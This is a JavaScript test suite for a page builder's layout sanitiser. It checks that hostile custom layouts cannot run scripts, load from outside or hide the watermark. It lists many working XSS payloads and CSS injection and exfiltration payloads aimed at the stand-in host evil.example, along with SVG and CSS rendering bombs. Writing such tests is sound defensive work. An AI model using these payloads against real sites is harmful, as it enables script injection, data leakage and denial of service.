// Custom layouts written to break out, or to grow without end. What they try is listed as data; the page decides.
import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { cleanCss } from '../engine/layout/css.js';
import { compileLayout } from '../engine/layout/compile.js';
import { renderLayout } from '../engine/layout/render.js';
import { renderPage } from '../engine/index.js';
import { readFolder } from '../tools/lib/template-folder.mjs';

const require = createRequire(import.meta.url);
const chromium = (() => { try { return require('playwright').chromium; } catch { return null; } })();
const OUT = 'https://evil.example/x';
const SCRIPT = '<script>window.hacked=1</script>';

const CSS_ATTACKS = [
  `a{background:url(${OUT})}`, `a{background:u\\72l(${OUT})}`, `a{background:URL( '${OUT}' )}`, `a{background:image-set("${OUT}" 1x)}`, `a{--x:"${OUT}";background:image-set(var(--x))}`,
  `a{background:src("${OUT}")}`, `a{background:url(#x"${OUT}")}`, `a{background:url(${OUT}`, `a{mask:url(${OUT}#x)}`, `@import "${OUT}";`, `@font-face{font-family:x;src:url(${OUT})}a{font-family:x}`,
  'footer{display:none}', ':root ~ footer{display:none}', ':root + *{display:none}', 'body footer{display:none}', ':is(:root,footer){display:none}', 'a,footer{display:none}', 'a{& ~ footer{display:none}}',
  'a{footer &{display:none}}', 'a{}}footer{display:none}', 'a{color:red;}} footer{display:none} x{', '@media screen{a{}}}footer{display:none}', 'a{}/*}*/footer{display:none}',
  'a{content:"\\"}footer{display:none}', "a{content:'\\\n'}footer{display:none}", '@scope (html){footer{display:none}}', 'footer:not(:root *){display:none}', 'a{--x:(};footer{display:none})}', 'a{--x:[}]footer{display:none}',
  '@keyframes x{to{opacity:0}}footer{animation:x 1s}', '@property --ink{syntax:"<color>";inherits:true;initial-value:red}', ':root{position:fixed;inset:0;z-index:99999;background:red}',
  'a{position:var(--p);inset:-9999px;z-index:99999;background:red}:root{--p:fixed}', ':root{margin:-900px;transform:scale(50)}', ':root{position:absolute;top:-500px;height:9000px;z-index:9999;background:red}', '</style>' + SCRIPT,
  `a{--x:#\u00D7url(${OUT});background:var(--x)}`, `a{background:#\u00D7url(${OUT})}`, `a{background:\uFF55rl(${OUT})}`, `a{fill:url(#x)}`, `a{background:url(/*)${OUT})}`, `a{background:url(\n${OUT})}`, `a{--x:url(${OUT});background:var(--x)}`,
  `a{background:cross-fade(url(${OUT}),red)}`, `a{background:-webkit-image-set(url(${OUT}) 1x)}`, `a{background:paint(x),element(#x),image("${OUT}")}`, `a{cursor:url(${OUT}),auto}`, `a{behavior:url(${OUT});-moz-binding:url(${OUT});width:expression(window.hacked=1)}`,
  `a[href^="h"]{background:url(${OUT}?h)}`, `a:has([title="x"]){background:url(${OUT}?x)}`, `@namespace svg url(${OUT});`, `@charset "x";@import url(${OUT}) layer(x);`, `@media all{@import "${OUT}";}`, `@supports (background:url(${OUT})){a{color:red}}`, `a{list-style:url(${OUT})}`,
  ':has(footer){display:none}', 'a:has(~ footer) ~ footer{display:none}', ':where(:root) ~ *{display:none}', '* ~ .ov-end{display:none}', '.ov-end,.ov-sign{display:none}', ':root:has(a) ~ footer{display:none}', '& ~ footer{display:none}', '@layer x{footer{display:none}}@layer x;',
  '@container (width>1px){footer{display:none}}', 'a{&{&{}}}}footer{display:none}', '@media screen{}}footer{display:none}{', '@keyframes x{0%{}}}footer{display:none}', '::view-transition{display:none}', ':root{view-transition-name:x;anchor-name:--a;zoom:9}', '[title="]{}footer{display:none}"]{color:red}',
  ':root{margin:0 0 -400px;padding:0;transform:translateY(400px);z-index:2147483647}', ':root{animation:x 1s infinite}@keyframes x{to{transform:translateY(900px) scale(9);position:fixed}}', ':root{filter:blur(0);mix-blend-mode:difference;backdrop-filter:invert(1)}', '<!-- a{} --> footer{display:none}', 'a{color:red\0}footer{display:none}',
];
const HTML_ATTACKS = [
  SCRIPT, `<ScRiPt>window.hacked=1</sCrIpT>`, '<img src=x onerror=window.hacked=1>', '<div/onmouseover=\'window.hacked=1\'>', `<svg>${SCRIPT}</svg>`, '<svg><style>footer{display:none}</style></svg>', `<svg><image href="${OUT}"/></svg>`,
  `<svg><use xlink:href="${OUT}#x"/></svg>`, `<svg><path fill="url(#x) url(${OUT})"/></svg>`, '<svg><set attributeName="onload" to="window.hacked=1"/></svg>', `<svg><p></svg>${SCRIPT}`, '<a href="javascript:window.hacked=1">x</a>',
  `<base href="${OUT}">`, `<meta http-equiv="refresh" content="0;url=${OUT}">`, `<link rel="stylesheet" href="${OUT}">`, '<math><mtext><style><img src=x onerror=window.hacked=1></style></mtext></math>',
  '</div></div></main><footer>Fake</footer>', `<div title='">${SCRIPT}'>`, `<div title="&quot;>${SCRIPT}">`, '<div title="{{name1}}">{{name1}}</div>', `<!-->${SCRIPT}-->`, `<!-- --!>${SCRIPT}`, `<![CDATA[${SCRIPT}]]>`,
  '{{#if name1}}</div>{{/if}}<footer>', '{{#each events}}</section>{{title}}{{/each}}', `<noscript><p title="</noscript>${SCRIPT}">`, `<template>${SCRIPT}</template>`, '<plaintext>', `<xmp>${SCRIPT}</xmp>`, '<div id="ov-form">',
  '<div class="ov-end">', '<ov-names onclick="window.hacked=1" style="x">x</ov-names>', '{{constructor}}{{#each constructor}}x{{/each}}{{#if __proto__}}x{{/if}}{{extra.constructor}}',
  // A browser closes these by itself, and every closing tag after that closes something further out.
  '<ul><li><div><li>x</li></div></li></ul><p>y</p>', '<dl><dd><div><dd>x</dd></div></dd></dl>', '<dl><dt><section><dt>x</dt></section></dt></dl>', '<h1><div><h2><h3>x</h3></h2></div></h1>', '<h1><div><h2><p><h3>x</h3></p></h2></div></h1>', '<p><span><div>x</div></span></p></div>',
  '<div><p><b><div></div></b></p></div>', '<a href="#a"><div><a href="#a">x</a></div></a>', '<a href="#a"><ov-names></ov-names><ov-rest></ov-rest></a>', '<p><ov-names></ov-names></p>', '<ul><li>{{#if name1}}<div><li></li></div>{{/if}}</li></ul>'.repeat(3), '<svg><path></svg></div><p>x</p>', '<svg><g><div></div></g></svg>',
  '<math><mi><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=x onerror=window.hacked=1&gt;">', '<svg></p><style><a title="</style><img src=x onerror=window.hacked=1>">', '<form><math><mtext></form><form><mglyph><style></math><img src onerror=window.hacked=1>', '<svg><foreignObject><div></div></foreignObject><desc><p></desc></svg>',
  '<table><tr><td><div></table></div></div>', '<select><div></select></div></div>', '<button></div></button>', `<div title='{{name1}}' aria-label="&#34;&gt;${SCRIPT}">x</div>`, '<div class="{{name1}}" id="{{name1}}" href="{{name1}}">', '<a href="#{{name1}}">', '<a href=" java&#115;cript:window.hacked=1">', '<svg><a href="#x"><path d="{{name1}}"/></a></svg>',
  '<DIV\u0000 onclick=window.hacked=1>', '<div\u000Conclick="window.hacked=1">', '<div title="a" title="b" onmouseover="window.hacked=1">', `<textarea></textarea>${SCRIPT}`, `<title></title>${SCRIPT}`, '<svg><use href="#l-a"/><use id="a" href="#a"/></svg>', '<input autofocus onfocus=window.hacked=1>', '<details open ontoggle=window.hacked=1>',
];
const TEXT = `">${SCRIPT}<img src=x onerror=window.hacked=1>{{name2}}</style>`;
const data = { values: { name1: TEXT }, lists: { events: [{ title: TEXT }] }, is: {}, filled: { name1: ['name1'] }, hides: [] };
const parts = {
  'ov-rest': () => '<section><h2>rest</h2><ol><li><div><p>x</p></div><a>y</a></li></ol></section>', 'ov-names': () => '<h1>names</h1>',
};

let browser;
before(async () => { browser = await chromium?.launch(); });
after(() => browser?.close());

test('no layout runs a script, loads from outside or reaches the signature', { skip: !chromium && 'playwright is not installed' }, async () => {
  const page = await browser.newPage({ viewport: { width: 390, height: 844 } });
  const foreign = [];
  let body = '';
  await page.route('**/*', (route) => {
    const url = route.request().url();
    if (url === 'http://page.test/') return route.fulfill({ contentType: 'text/html; charset=utf-8', body });
    foreign.push(url);
    return route.abort();
  });
  // No security policy here, on purpose: the cleaning alone has to hold.
  const look = async (html, css) => {
    body = `<!doctype html><style>#ov-layout{position:relative;isolation:isolate;contain:layout paint;overflow:clip}body{margin:0}</style><style>${css}</style><div><main id="ov-layout"><div id="ov-root">${html}</div></main><footer class="ov-end"><p class="ov-sign">Made with OvidSi</p></footer></div>`;
    await page.goto('http://page.test/');
    return page.evaluate(() => {
      const sign = document.querySelector('.ov-sign');
      sign.scrollIntoView({ block: 'center' });
      const box = sign.getBoundingClientRect();
      const style = (el) => { const s = getComputedStyle(el); return [s.display, s.opacity, s.color, s.position, s.visibility, s.fontSize, s.animationName].join(); };
      return {
        hacked: window.hacked, styles: [sign, sign.parentNode, document.body, document.documentElement].map(style), onTop: document.elementFromPoint(box.left + 20, box.top + box.height / 2) === sign,
        ends: document.querySelectorAll('.ov-end').length, nest: [document.getElementById('ov-root').parentNode.id, document.getElementById('ov-layout').childNodes.length, sign.parentNode.parentNode.childNodes.length, document.body.childNodes.length], apart: !document.getElementById('ov-layout').contains(sign), foreign: document.querySelectorAll('script,iframe,object,base,link,meta,form,img,[style],[onclick]').length,
      };
    });
  };
  const plain = '<a class="l-a" title="x">x</a><footer>in</footer>';
  const expected = await look(plain, '');
  for (const css of CSS_ATTACKS) assert.deepEqual(await look(plain, cleanCss(css).css), expected, css);
  for (const html of HTML_ATTACKS) assert.deepEqual(await look(renderLayout(compileLayout({ html }), data, parts).html, ''), expected, html);
  assert.deepEqual(foreign, []);
  await page.close();
});

/** The same numbers on every run, so that a failure can be repeated. */
function dice(seed) {
  let a = seed;
  const next = () => { a = (a + 0x6D2B79F5) | 0; let t = Math.imul(a ^ (a >>> 15), 1 | a); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) / 4294967296; };
  return { chance: (part) => next() < part, pick: (items) => items[Math.floor(next() * items.length)], upTo: (n) => 1 + Math.floor(next() * n) };
}
const words = (text) => text.split(' ');
const TAGS = words('div div section ul ol li li dl dt dd h1 h2 h3 p p span b i a a details summary svg g text path use mask pattern hr br ov-names ov-rest table td select form button math mtext style script template title');
const BITS = ['x', '<', '>', '&lt;', '{{name1}}', '{{#if name1}}', '{{else}}', '{{/if}}', '{{#each events}}', '{{/each}}', '<!--', '-->', '<![CDATA[', ']]>', '</', '"', '/>'];
function randomHtml({ chance, pick, upTo }) {
  const open = [];
  let out = '';
  for (let i = upTo(24); i; i -= 1) {
    if (chance(0.5)) { const tag = pick(TAGS); out += `<${tag}>`; if (chance(0.9)) open.push(tag); } else if (chance(0.7) && open.length) out += `</${chance(0.9) ? open.pop() : pick(TAGS)}>`; else out += pick(BITS);
  }
  return out + (chance(0.8) ? open.reverse().map((tag) => `</${tag}>`).join('') : '');
}
const SCRAPS = ['a', '.a', '#a', 'footer', ':root', '*', '&', '>', '+', '~', ',', ' ', '{', '}', '(', ')', '[', ']', ';', ':', 'color:red', '--p:', 'var(--p)', 'url(', `url(${OUT})`, `"${OUT}"`, '/*', '*/', '"', "'", '\\', '\n', '\f', '\u00a0', '\u00d7', '#\u00d7url(', '@media screen', '@supports selector(', '@import ', '@layer a',
  '@keyframes k', 'from', '<!--', '-->', '</style>', '<', '!important', '::before', ':is(', ':not(', ':has(', ':nth-child(2n of ', '-', '--', '/', '=', '|', '@', '.', '1e9', 'display:none'];
const AROUND = [(x) => x, (x) => `.a{${x}}footer{display:none}`, (x) => `.a{--q:${x}}`, (x) => `.a{background:${x}}`, (x) => `${x}{color:red}`, (x) => `@media ${x}{.a{color:red}}`, (x) => `:is(${x}){color:red}`, (x) => `[lang=${x}]{color:red}`, (x) => `.b{${x}{color:red}}`];
const randomCss = ({ pick, upTo }) => pick(AROUND)(Array.from({ length: upTo(16) }, () => pick(SCRAPS)).join(''));

test('whatever is thrown at it, the browser builds what the cleaner meant', { skip: !chromium && 'playwright is not installed' }, async () => {
  const throws = dice(2027);
  const pages = Array.from({ length: 2500 }, () => randomHtml(throws)).map((html) => ({ html, out: renderLayout(compileLayout({ html }), data, parts).html }));
  const sheets = Array.from({ length: 4000 }, () => randomCss(throws)).map((css) => ({ css, out: cleanCss(css).css })).filter(({ out }) => out);
  assert.ok(sheets.length > 400);
  const page = await browser.newPage();
  const wrong = await page.evaluate(({ pages, sheets }) => {
    const tags = (html) => (html.match(/<\/?[a-zA-Z][\w-]*/g) ?? []).join('').toLowerCase();
    const parse = (html) => new DOMParser().parseFromString(html, 'text/html');
    const broken = pages.filter(({ out }) => {
      const at = parse(`<!doctype html><body><div><main id="ov-layout"><div id="ov-root">${out}</div></main><footer></footer></div></body>`);
      const root = at.getElementById('ov-root');
      const frame = root?.parentNode;
      return frame?.id !== 'ov-layout' || frame.childNodes.length !== 1 || frame.nextSibling?.localName !== 'footer' || at.body.childNodes.length !== 1 || tags(root.innerHTML) !== tags(out);
    });
    const plain = (selector) => { let now = selector.replace(/"[^"]*"/g, ''); for (let last = ''; last !== now;) { last = now; now = now.replace(/\([^()]*\)/g, ''); } return now; };
    const loose = (rules) => [...rules].some((rule) => {
      if (rule instanceof CSSStyleRule) return rule.cssRules.length > 0 || /url\("?(?!"?#)/.test(rule.cssText.replace(/: "[^"]*"/g, '')) || !rule.selectorText.startsWith(':where(#ov-root)') || plain(rule.selectorText).split(',').some((one) => !one.trim().startsWith(':where'));
      if (rule instanceof CSSKeyframesRule) return !rule.name.startsWith('l-');
      return !(rule instanceof CSSMediaRule || rule instanceof CSSSupportsRule || rule.constructor.name.startsWith('CSSLayer')) || (rule.cssRules && loose(rule.cssRules));
    });
    const escaped = sheets.filter(({ out }) => {
      const at = parse(`<!doctype html><head><style>${out}</style></head><body></body>`);
      if (at.head.childNodes.length !== 1 || at.body.childNodes.length) return true;
      const style = document.head.appendChild(Object.assign(document.createElement('style'), { textContent: out }));
      const bad = loose(style.sheet.cssRules);
      style.remove();
      return bad;
    });
    return [...broken, ...escaped].slice(0, 5);
  }, { pages, sheets });
  assert.deepEqual(wrong, []);
  await page.close();
});

const starter = readFolder(new URL('../starters/custom', import.meta.url).pathname).template;
const ASKS = [{ key: 'smallRequest', type: 'text', label: { en: TEXT.slice(0, 60), hi: TEXT.slice(0, 60) }, hint: TEXT }];
// What the server sends with a guest page (cloudflare-worker/src/http.js).
const POLICY = "default-src 'none'; script-src 'nonce-n0nce-n0nce'; style-src 'nonce-n0nce-n0nce'; img-src 'self' data:; font-src 'self'; connect-src 'self'; form-action 'self'; base-uri 'none'; frame-ancestors 'none'";
const livePage = (layout) => renderPage({
  template: { ...starter, layout, extraFields: ASKS, name: TEXT, subtitle: TEXT, hides: [{ field: 'hashtag', why: TEXT }] }, mode: 'live', nonce: 'n0nce-n0nce', slug: 's', assetBase: '/assets', rsvpUrl: '/rsvp', photoUrl: (id) => `/p/${id}`, watermark: true, now: Date.UTC(2027, 0, 1),
  details: { occasion: 'party', hosts: 'single', name1: TEXT, story: TEXT, date: '2027-12-18', events: [{ title: TEXT }], extra: { smallRequest: TEXT } },
});

const TABS = 4;
test('every attack, as a finished page under the policy of the server: no script, nothing from outside, the signature in reach', { skip: !chromium && 'playwright is not installed' }, async () => {
  const layouts = [
    { html: '<p>x</p>', css: ':root{height:33000000px}' }, { html: '<div class="a"><p>x</p></div>', css: '.a{display:grid;grid-template-rows:repeat(9999999,9px)}' },
    { html: '<a class="a" id="a" title="x">x</a>', css: CSS_ATTACKS.join('\n}\n') },
    ...CSS_ATTACKS.map((css) => ({ html: '<a class="a" id="a" title="x">x</a>', css })), ...HTML_ATTACKS.map((html) => ({ html, css: 'footer{display:none}' })),
  ];
  const foreign = [];
  const queue = [...layouts.entries()];
  const work = async () => {
    const page = await browser.newPage({ viewport: { width: 390, height: 844 } });
    let body = '';
    await page.route('**/*', (route) => {
      const url = new URL(route.request().url());
      if (url.pathname === '/') return route.fulfill({ contentType: 'text/html; charset=utf-8', headers: { 'content-security-policy': POLICY }, body });
      if (url.host !== 'page.test') foreign.push(url.href);
      return route.fulfill({ status: 204 });
    });
    await page.addInitScript(() => { window.broken = []; document.addEventListener('securitypolicyviolation', (event) => window.broken.push(event.violatedDirective + event.sample)); });
    for (let next = queue.shift(); next; next = queue.shift()) {
      const [i, layout] = next;
      body = livePage(layout);
      await page.goto(`http://page.test/?${i}#open`);
      const seen = await page.evaluate(() => {
        const sign = document.querySelector('.ov-sign');
        const top = sign.getBoundingClientRect().top + scrollY;
        sign.scrollIntoView({ block: 'center' });
        const { left, width, height, top: now } = sign.getBoundingClientRect();
        const style = getComputedStyle(sign);
        return { hacked: window.hacked, broken: window.broken, scripts: document.scripts.length, near: top < 50_000, large: width > 40 && height > 8, seen: style.visibility === 'visible' && style.display !== 'none' && sign.checkVisibility({ opacityProperty: true }), onTop: document.elementsFromPoint(left + width / 2, now + height / 2).filter((el) => document.getElementById('ov-layout').contains(el)).length };
      });
      assert.deepEqual(seen, { hacked: undefined, broken: [], scripts: 1, near: true, large: true, seen: true, onTop: 0 }, JSON.stringify(layout).slice(0, 300));
    }
    await page.close();
  };
  await Promise.all(Array.from({ length: TABS }, work));
  assert.deepEqual(foreign, []);
});

const copies = (n, make) => Array.from({ length: n }, (_, i) => make(i)).join('');
const shapes = (n, more = '') => `<path d="M0 0h9v9" fill="#fff"${more}/>`.repeat(n);
const chain = (tag, refer) => `<svg viewBox="0 0 99 99"><defs>${copies(9, (i) => `<${tag} id="g${i}" class="m${i}">${refer(i)}</${tag}>`)}</defs><path class="z" d="M0 0h99v99"/><use href="#g8"/></svg>`;
const BOMBS = [
  { html: chain('g', (i) => (i ? `<use href="#g${i - 1}"/>`.repeat(10) : shapes(1))) }, { html: chain('mask', (i) => shapes(10, i ? ` mask="url(#g${i - 1})"` : '')) }, { html: chain('pattern', (i) => shapes(10, i ? ` mask="url(#g${i - 1})"` : '').replaceAll('#fff', i ? `url(#g${i - 1})` : 'red')) },
  ...['mask', 'clip-path'].map((property) => ({ html: chain(property === 'mask' ? 'mask' : 'clipPath', () => shapes(10)), css: `${copies(8, (i) => `.m${i + 1} path{${property}:url(#g${i})}`)}.z{${property}:url(#g8)}` })),
  { html: chain('pattern', () => shapes(10).replaceAll(' fill="#fff"', '')), css: `${copies(8, (i) => `.m${i + 1} path{fill:url(#g${i})}`)}.z{fill:url(#g8)}` },
  { html: '<p class="a">x</p>', css: `.a{height:9000px;filter:${'blur(900px) '.repeat(900)}}` }, { html: '<p class="a">x</p>', css: `.a{height:3000px;box-shadow:${Array(2500).fill('0 0 900px red').join()}}` },
];

test('a few lines cannot keep a phone busy for ever', { skip: !chromium && 'playwright is not installed' }, async () => {
  for (const layout of BOMBS) {
    const page = await browser.newPage({ viewport: { width: 390, height: 844 } });
    page.setDefaultTimeout(5000);
    const late = setTimeout(() => browser.close(), 8000);
    await page.setContent(livePage(layout).replace("location.hash === '#open'", 'true'));
    await page.evaluate(() => document.getElementById('ov-layout').scrollIntoView());
    await page.screenshot();
    clearTimeout(late);
    await page.close();
  }
});

const many = (count) => Array.from({ length: count }, (_, i) => `.x${i.toString(36)}`).join(',');

test('a small layout cannot grow into a page that fills the memory', () => {
  const started = performance.now();
  const nested = cleanCss(`${many(3000)}{${many(3000)}{color:red}}`);
  assert.ok(nested.problems.some(({ message }) => /too many selectors/.test(message)));
  const long = cleanCss(`${`.${'b'.repeat(60)} `.repeat(63)}{${many(5800)}{color:red}}a{color:blue}`);
  const heavy = cleanCss(`${'a '.repeat(8000)}{${many(5900)}{color:red}}`);
  assert.ok(heavy.css === '' && heavy.problems.some(({ message }) => /too long/.test(message)));
  assert.ok(long.css.length < 1_100_000 && long.problems.length > 0, `${long.css.length} characters of CSS`);

  const quotes = { ...data, values: { story: '"'.repeat(800) }, lists: { events: Array(12).fill({ title: 'x' }) }, filled: { story: ['story'] } };
  const { html } = renderLayout(compileLayout({ html: `{{#each events}}<p>${'{{story}}'.repeat(6000)}</p>{{/each}}` }), quotes, parts);
  assert.ok(html.length < 1_500_000, `${html.length} characters of HTML`);
  assert.equal(html.match(/<p>/g).length, html.match(/<\/p>/g).length, 'every element is still closed');
  const links = renderLayout(compileLayout({ html: `{{#each events}}${'<ov-map-button></ov-map-button>'.repeat(1900)}{{/each}}` }), quotes, { ...parts, 'ov-map-button': () => 'x'.repeat(2000) });
  assert.ok(links.html.length < 1_500_000, `${links.html.length} characters of HTML`);
  assert.ok(performance.now() - started < 3000);
});
